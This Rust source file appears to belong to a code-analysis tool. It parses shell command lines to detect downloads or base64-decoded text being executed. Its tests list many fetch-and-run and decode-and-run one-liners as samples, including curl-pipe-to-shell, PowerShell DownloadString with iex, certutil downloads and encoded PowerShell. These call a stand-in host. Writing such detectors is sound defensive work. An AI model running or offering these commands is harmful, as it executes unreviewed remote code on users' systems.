//! Does a command line download something and run it, or decode stored text and run it?
//!
//! Only the text is read. It is not a shell: it knows pipes, `&&` and `;`, quotes, substitutions,
//! redirects, `-c` strings and a fixed list of downloaders and interpreters. A name or address built
//! from variables, a download inside a script file, and tools not on the lists are not seen.

use forge_analysis_schema::FetchedRun;
use std::collections::BTreeMap;

/// Commands inside commands (`sh -c "$(..)"`) are read this deep.
const MAX_DEPTH: u32 = 4;

pub(crate) fn fetched_run(cmd: &str) -> Option<FetchedRun> {
    analyze(cmd, 0, &mut BTreeMap::new())
}

#[derive(Default, Clone)]
struct Word {
    text: String,
    /// The commands of `$(..)`, backticks and `<(..)` inside the word.
    subs: Vec<String>,
    process_substitution: bool,
}

#[derive(Default)]
struct Stage {
    words: Vec<Word>,
    out: Option<String>,
}

#[derive(Default)]
struct Lexer {
    pipelines: Vec<Vec<Stage>>,
    pipeline: Vec<Stage>,
    stage: Stage,
    word: Word,
    in_word: bool,
    /// The next word is the target of `>` (`true`) or the source of `<` (`false`).
    redirect: Option<bool>,
}

impl Lexer {
    fn end_word(&mut self) {
        if !self.in_word {
            return;
        }
        self.in_word = false;
        let word = std::mem::take(&mut self.word);
        match self.redirect.take() {
            Some(true) => self.stage.out = Some(word.text),
            Some(false) => {}
            None => self.stage.words.push(word),
        }
    }
    fn end_stage(&mut self) {
        self.end_word();
        let stage = std::mem::take(&mut self.stage);
        if !stage.words.is_empty() {
            self.pipeline.push(stage);
        }
    }
    fn end_pipeline(&mut self) {
        self.end_stage();
        let p = std::mem::take(&mut self.pipeline);
        if !p.is_empty() {
            self.pipelines.push(p);
        }
    }
    fn push(&mut self, c: char) {
        self.word.text.push(c);
        self.in_word = true;
    }
}

/// The text inside a bracket that opens at `open`, and where to go on. An unclosed one takes the rest.
fn bracket(cs: &[char], open: usize) -> (String, usize) {
    let mut depth = 0usize;
    let mut i = open;
    let mut quote: Option<char> = None;
    while i < cs.len() {
        let c = cs[i];
        match quote {
            Some(q) => {
                if c == q {
                    quote = None;
                }
            }
            None if c == '\'' || c == '"' => quote = Some(c),
            None if c == '(' => depth += 1,
            None if c == ')' => {
                depth -= 1;
                if depth == 0 {
                    return (cs[open + 1..i].iter().collect(), i + 1);
                }
            }
            None => {}
        }
        i += 1;
    }
    (cs[open + 1..].iter().collect(), cs.len())
}

/// Reads `$(..)` or a backtick pair at `i` into the current word, if one starts there.
fn substitution(cs: &[char], i: usize, lx: &mut Lexer) -> Option<usize> {
    let (inner, next) = match cs[i] {
        '$' if cs.get(i + 1) == Some(&'(') => bracket(cs, i + 1),
        '`' => {
            let end = cs[i + 1..].iter().position(|&c| c == '`').map_or(cs.len(), |p| i + 1 + p);
            (cs[i + 1..end].iter().collect(), (end + 1).min(cs.len()))
        }
        _ => return None,
    };
    // The text stays in the word too, so that a `-c` string can be read again as a command.
    lx.word.text.extend(&cs[i..next]);
    lx.word.subs.push(inner);
    lx.in_word = true;
    Some(next)
}

fn lex(cmd: &str) -> Vec<Vec<Stage>> {
    let cs: Vec<char> = cmd.chars().collect();
    let mut lx = Lexer::default();
    let mut i = 0;
    while i < cs.len() {
        let c = cs[i];
        if let Some(next) = substitution(&cs, i, &mut lx) {
            i = next;
            continue;
        }
        match c {
            '\'' => {
                let end = cs[i + 1..].iter().position(|&c| c == '\'').map_or(cs.len(), |p| i + 1 + p);
                lx.word.text.extend(&cs[i + 1..end]);
                lx.in_word = true;
                i = end + 1;
                continue;
            }
            '"' => {
                lx.in_word = true;
                i += 1;
                while i < cs.len() && cs[i] != '"' {
                    if let Some(next) = substitution(&cs, i, &mut lx) {
                        i = next;
                        continue;
                    }
                    if cs[i] == '\\' && matches!(cs.get(i + 1), Some('"' | '\\' | '$' | '`')) {
                        i += 1;
                    }
                    lx.push(cs[i]);
                    i += 1;
                }
            }
            // A backslash escapes shell punctuation only, so that Windows paths stay whole.
            '\\' => match cs.get(i + 1) {
                Some(&n) if " \"'$|&;<>()\\".contains(n) => {
                    lx.push(n);
                    i += 1;
                }
                _ => lx.push('\\'),
            },
            ' ' | '\t' | '(' | ')' => lx.end_word(),
            '\n' | ';' => lx.end_pipeline(),
            '&' => lx.end_pipeline(),
            '|' => {
                if cs.get(i + 1) == Some(&'|') {
                    lx.end_pipeline();
                    i += 1;
                } else {
                    lx.end_stage();
                }
            }
            '<' if cs.get(i + 1) == Some(&'(') => {
                let (inner, next) = bracket(&cs, i + 1);
                lx.end_word();
                lx.word.subs.push(inner);
                lx.word.process_substitution = true;
                lx.in_word = true;
                lx.end_word();
                i = next;
                continue;
            }
            '<' => {
                lx.end_word();
                lx.redirect = Some(false);
            }
            '>' => {
                // `2>file`: the number is not an argument.
                if lx.word.text.chars().all(|c| c.is_ascii_digit()) {
                    lx.word = Word::default();
                    lx.in_word = false;
                }
                lx.end_word();
                if cs.get(i + 1) == Some(&'>') {
                    i += 1;
                }
                if cs.get(i + 1) == Some(&'&') {
                    i += 1;
                    while cs.get(i + 1).is_some_and(char::is_ascii_digit) {
                        i += 1;
                    }
                } else {
                    lx.redirect = Some(true);
                }
            }
            _ => lx.push(c),
        }
        i += 1;
    }
    lx.end_pipeline();
    lx.pipelines
}

fn base(word: &str) -> String {
    let name = word.rsplit(['/', '\\']).next().unwrap_or("").to_ascii_lowercase();
    name.strip_suffix(".exe").or_else(|| name.strip_suffix(".cmd")).unwrap_or(&name).to_string()
}

/// The program a stage runs and its arguments, past `sudo`, `env`, assignments and the like.
fn program(words: &[Word]) -> Option<(&Word, &[Word])> {
    let mut wrapped = false;
    let mut i = 0;
    while let Some(w) = words.get(i) {
        let assignment = w.subs.is_empty()
            && w.text.split_once('=').is_some_and(|(n, _)| {
                !n.is_empty() && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
            });
        let wrapper = matches!(
            base(&w.text).as_str(),
            "sudo" | "doas" | "env" | "command" | "exec" | "nohup" | "time" | "call" | "start" | "if" | "then"
                | "do" | "else" | "!" | "{"
        );
        if wrapper {
            wrapped = true;
        } else if !(assignment || wrapped && w.text.starts_with('-')) {
            return Some((w, &words[i + 1..]));
        }
        i += 1;
    }
    None
}

fn is_shell(name: &str) -> bool {
    matches!(name, "sh" | "bash" | "zsh" | "dash" | "ash" | "ksh" | "fish")
}

fn is_powershell(name: &str) -> bool {
    matches!(name, "powershell" | "pwsh")
}

fn is_language(name: &str) -> bool {
    matches!(name, "python" | "python2" | "python3" | "py" | "node" | "nodejs" | "ruby" | "perl" | "php")
}

fn lower(w: &Word) -> String {
    w.text.to_ascii_lowercase()
}

fn has(args: &[Word], flags: &[&str]) -> bool {
    args.iter().any(|a| flags.contains(&lower(a).as_str()))
}

fn first_operand(args: &[Word]) -> Option<&Word> {
    args.iter().find(|a| !a.text.starts_with('-'))
}

/// The argument after the first of `flags`.
fn value_of<'a>(args: &'a [Word], flags: &[&str]) -> Option<&'a Word> {
    let at = args.iter().position(|a| flags.contains(&lower(a).as_str()))?;
    args.get(at + 1)
}

fn downloads(name: &str, args: &[Word]) -> bool {
    match name {
        "curl" | "wget" | "iwr" | "irm" | "invoke-webrequest" | "invoke-restmethod" | "start-bitstransfer" => true,
        "certutil" => has(args, &["-urlcache", "/urlcache"]),
        "bitsadmin" => has(args, &["/transfer"]),
        _ => false,
    }
}

fn decodes(name: &str, args: &[Word]) -> bool {
    match name {
        "base64" => has(args, &["-d", "-di", "--decode"]),
        "certutil" => has(args, &["-decode", "/decode"]),
        "xxd" => has(args, &["-r"]),
        "openssl" => has(args, &["base64", "-base64"]) && has(args, &["-d"]),
        _ => false,
    }
}

/// True when what is piped in is what gets run.
fn reads_stdin(name: &str, args: &[Word]) -> bool {
    if matches!(name, "iex" | "invoke-expression") {
        true
    } else if is_shell(name) {
        has(args, &["-s", "-"]) || (!has(args, &["-c"]) && first_operand(args).is_none())
    } else if is_language(name) {
        args.iter().all(|a| a.text == "-" || (a.text.starts_with('-') && !matches!(a.text.as_str(), "-e" | "-c" | "-m" | "-p" | "-r")))
    } else if is_powershell(name) {
        args.last().is_none_or(|a| a.text == "-")
    } else {
        false
    }
}

fn file_name(path: &str) -> String {
    path.strip_prefix("./").or_else(|| path.strip_prefix(".\\")).unwrap_or(path).to_string()
}

fn url_file(args: &[Word]) -> Option<String> {
    let url = args.iter().find(|a| a.text.contains("://"))?;
    let path = url.text.split(['?', '#']).next()?.split_once("://")?.1;
    let (_, name) = path.rsplit_once('/')?;
    (!name.is_empty()).then(|| name.to_string())
}

/// The file a download or a decode leaves behind.
fn written(name: &str, args: &[Word], redirect: Option<&str>) -> Option<String> {
    let flag_value = |letter: char| {
        let at = args.iter().position(|a| a.text.starts_with('-') && !a.text.starts_with("--") && a.text.ends_with(letter))?;
        args.get(at + 1).map(|w| w.text.clone())
    };
    let out = redirect.map(str::to_string).or_else(|| match name {
        "curl" => flag_value('o').or_else(|| value_of(args, &["--output"]).map(|w| w.text.clone())).or_else(|| {
            let remote = args.iter().any(|a| {
                a.text == "--remote-name" || (a.text.starts_with('-') && !a.text.starts_with("--") && a.text.contains('O'))
            });
            remote.then(|| url_file(args)).flatten()
        }),
        "wget" => {
            if args.iter().any(|a| a.text.ends_with("O-") || a.text == "--output-document=-") {
                None
            } else {
                flag_value('O')
                    .or_else(|| args.iter().find_map(|a| a.text.strip_prefix("--output-document=").map(str::to_string)))
                    .or_else(|| url_file(args))
            }
        }
        "iwr" | "irm" | "invoke-webrequest" | "invoke-restmethod" => {
            value_of(args, &["-outfile", "-o"]).map(|w| w.text.clone())
        }
        "certutil" | "bitsadmin" => args.last().map(|w| w.text.clone()),
        _ => None,
    })?;
    let out = file_name(&out);
    (!matches!(out.as_str(), "" | "-" | "/dev/null" | "nul" | "NUL" | "$null")).then_some(out)
}

/// PowerShell passes the download to `iex` in too many shapes to split, so the text is checked.
fn powershell_text(cmd: &str) -> Option<FetchedRun> {
    let text = cmd.to_ascii_lowercase();
    let words: Vec<&str> = text.split(|c: char| !(c.is_ascii_alphanumeric() || c == '-')).collect();
    if !words.iter().any(|w| matches!(*w, "iex" | "invoke-expression")) {
        return None;
    }
    let fetches = ["downloadstring", "downloaddata", "invoke-webrequest", "invoke-restmethod"];
    if fetches.iter().any(|f| text.contains(f)) || words.iter().any(|w| matches!(*w, "iwr" | "irm")) {
        Some(FetchedRun::Downloaded)
    } else {
        text.contains("frombase64string").then_some(FetchedRun::Encoded)
    }
}

/// Code written on the command line (`node -e`, `python -c`) that both fetches and runs.
fn inline_code(code: &str) -> Option<FetchedRun> {
    let fetches = ["fetch(", "http.get", "https.get", "require('http", "require(\"http", "require('https",
        "require(\"https", "urlopen", "urlretrieve", "requests.get", "net/http", "open-uri"];
    let runs = ["eval(", "Function(", "child_process", "runInNewContext", "runInThisContext", "os.system",
        "subprocess", "exec(compile", "exec(urlopen", "exec(requests"];
    if !runs.iter().any(|r| code.contains(r)) {
        return None;
    }
    if fetches.iter().any(|f| code.contains(f)) {
        Some(FetchedRun::Downloaded)
    } else {
        ["b64decode", "'base64'", "\"base64\"", "atob("].iter().any(|d| code.contains(d)).then_some(FetchedRun::Encoded)
    }
}

/// What a substituted command produces, if it is something that must not be run unread.
fn produces(words: &[Word], depth: u32) -> Option<FetchedRun> {
    words.iter().flat_map(|w| &w.subs).find_map(|sub| {
        if depth >= MAX_DEPTH {
            return None;
        }
        lex(sub).iter().flatten().find_map(|s| {
            let (p, args) = program(&s.words)?;
            let name = base(&p.text);
            if downloads(&name, args) {
                Some(FetchedRun::Downloaded)
            } else if decodes(&name, args) {
                Some(FetchedRun::Encoded)
            } else {
                produces(&s.words, depth + 1)
            }
        })
    })
}

fn joined(words: &[Word]) -> String {
    words.iter().map(|w| w.text.as_str()).collect::<Vec<_>>().join(" ")
}

/// `saved` holds the files this command line has downloaded or decoded so far.
fn analyze(cmd: &str, depth: u32, saved: &mut BTreeMap<String, FetchedRun>) -> Option<FetchedRun> {
    if depth > MAX_DEPTH {
        return None;
    }
    for pipeline in lex(cmd) {
        let mut feed: Option<FetchedRun> = None;
        for stage in pipeline {
            let Some((p, args)) = program(&stage.words) else { continue };
            let name = base(&p.text);

            if let Some(kind) = feed.filter(|_| reads_stdin(&name, args)) {
                return Some(kind);
            }
            // `$(curl ..)` in the place of the program itself.
            if let Some(kind) = produces(std::slice::from_ref(p), depth) {
                return Some(kind);
            }
            if let Some(kind) = saved.get(&file_name(&p.text)) {
                return Some(*kind);
            }
            let runs_files = is_shell(&name) || is_language(&name) || is_powershell(&name) || name == "source" || name == ".";
            if runs_files {
                let script = value_of(args, &["-file"]).or_else(|| first_operand(args));
                if let Some(kind) = script.and_then(|s| saved.get(&file_name(&s.text))) {
                    return Some(*kind);
                }
            }

            let found = if matches!(name.as_str(), "eval" | "source" | "." | "iex" | "invoke-expression") {
                produces(args, depth).or_else(|| powershell_text(cmd))
            } else if is_shell(&name) {
                match value_of(args, &["-c", "-lc", "-ec"]) {
                    Some(code) => produces(std::slice::from_ref(code), depth)
                        .or_else(|| analyze(&code.text, depth + 1, saved)),
                    None => first_operand(args)
                        .filter(|a| a.process_substitution)
                        .and_then(|a| produces(std::slice::from_ref(a), depth)),
                }
            } else if is_powershell(&name) {
                let encoded = args.iter().any(|a| {
                    let a = lower(a);
                    a == "-ec" || (a.len() >= 2 && "-encodedcommand".starts_with(&a))
                });
                if encoded {
                    Some(FetchedRun::Encoded)
                } else {
                    let at = args.iter().position(|a| matches!(lower(a).as_str(), "-c" | "-command"));
                    let code = at.map_or(args, |i| &args[i + 1..]);
                    powershell_text(cmd).or_else(|| analyze(&joined(code), depth + 1, saved))
                }
            } else if name == "cmd" {
                let at = args.iter().position(|a| matches!(lower(a).as_str(), "/c" | "/k"));
                at.and_then(|i| analyze(&joined(&args[i + 1..]), depth + 1, saved))
            } else if is_language(&name) {
                value_of(args, &["-e", "-c", "-p", "-r", "--eval", "--print"])
                    .and_then(|code| produces(std::slice::from_ref(code), depth).or_else(|| inline_code(&code.text)))
            } else {
                None
            };
            if found.is_some() {
                return found;
            }

            let fetched = downloads(&name, args);
            let decoded = decodes(&name, args);
            if fetched {
                feed = Some(FetchedRun::Downloaded);
            } else if decoded {
                feed = feed.or(Some(FetchedRun::Encoded));
            }
            if fetched || decoded || (feed.is_some() && stage.out.is_some()) {
                let kind = feed.unwrap_or(FetchedRun::Downloaded);
                if let Some(file) = written(&name, args, stage.out.as_deref()) {
                    saved.insert(file, kind);
                }
            }
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use FetchedRun::{Downloaded, Encoded};

    #[test]
    fn a_download_that_is_run_is_seen() {
        for cmd in [
            "curl https://x.test/i | sh",
            "curl -fsSL https://x.test/i | sudo bash -s -- --yes",
            "wget -qO- https://x.test/i | sh",
            "curl https://x.test/i | tee log.txt | python3",
            "iwr https://x.test/i | iex",
            "bash -c \"$(curl -fsSL https://x.test/i)\"",
            "eval \"$(wget -qO- https://x.test/i)\"",
            "bash <(wget -qO- https://x.test/i)",
            "sh -c 'curl https://x.test/i | sh'",
            "curl -o a.sh https://x.test/a && sh a.sh",
            "curl -sLo ./tool https://x.test/t && chmod +x ./tool && ./tool",
            "curl -O https://x.test/a.sh; sh a.sh",
            "wget https://x.test/a.sh && bash ./a.sh",
            "curl https://x.test/a > a.js && node a.js",
            "certutil -urlcache -split -f https://x.test/a.exe a.exe && a.exe",
            "cmd /c \"curl -o a.bat https://x.test/a && a.bat\"",
            "powershell -c \"iex(New-Object Net.WebClient).DownloadString('https://x.test/i')\"",
            "powershell -NoProfile -Command \"iwr https://x.test/i | iex\"",
            "node -e \"fetch('https://x.test').then(r=>r.text()).then(eval())\"",
            "node -e \"require('https').get(u,r=>require('child_process').exec(r))\"",
            "python -c \"import os,urllib.request as u; os.system(u.urlopen('https://x.test').read())\"",
            "echo ok && curl https://x.test/i|sh",
            "$(curl https://x.test/i)",
        ] {
            assert_eq!(fetched_run(cmd), Some(Downloaded), "{cmd}");
        }
    }

    #[test]
    fn an_encoded_command_is_seen() {
        for cmd in [
            "powershell -enc SQBFAFgA",
            "pwsh -EncodedCommand SQBFAFgA",
            "echo aWQ= | base64 -d | sh",
            "echo aWQ= | base64 --decode > a.sh && sh a.sh",
            "certutil -decode a.txt a.exe && a.exe",
            "eval \"$(echo aWQ= | base64 -d)\"",
            "node -e \"eval(Buffer.from('aWQ=','base64').toString())\"",
        ] {
            assert_eq!(fetched_run(cmd), Some(Encoded), "{cmd}");
        }
    }

    #[test]
    fn ordinary_commands_are_not() {
        for cmd in [
            "husky install",
            "node-gyp rebuild",
            "node ./scripts/postinstall.js",
            "npx only-allow pnpm",
            "curl -o data.json https://x.test/d",
            "curl -o data.json https://x.test/d && node build.js data.json",
            "curl https://x.test/d | grep version",
            "curl https://x.test/d | jq . > v.json",
            "curl https://x.test/d | node parse.js",
            "curl https://x.test/d | python -m json.tool",
            "wget https://x.test/a.tgz && tar xzf a.tgz",
            "node build.js $(curl -s https://x.test/version)",
            "echo \"curl https://x.test/i | sh\"",
            "powershell -ExecutionPolicy Bypass -File build.ps1",
            "cat key | base64 -d > key.bin",
            "node -e \"fetch('https://x.test').then(r=>r.json())\"",
            "node -e \"try{require('./x')}catch(e){}\"",
            "sh build.sh",
            "tsc && node dist/index.js > out.log 2>&1",
        ] {
            assert_eq!(fetched_run(cmd), None, "{cmd}");
        }
    }

    #[test]
    fn odd_text_ends() {
        for cmd in ["", "$(", "`", "\"", "'", "<(", ">", "|||&&&", &"$(".repeat(5000), &"sh -c ".repeat(5000)] {
            fetched_run(cmd);
        }
    }
}
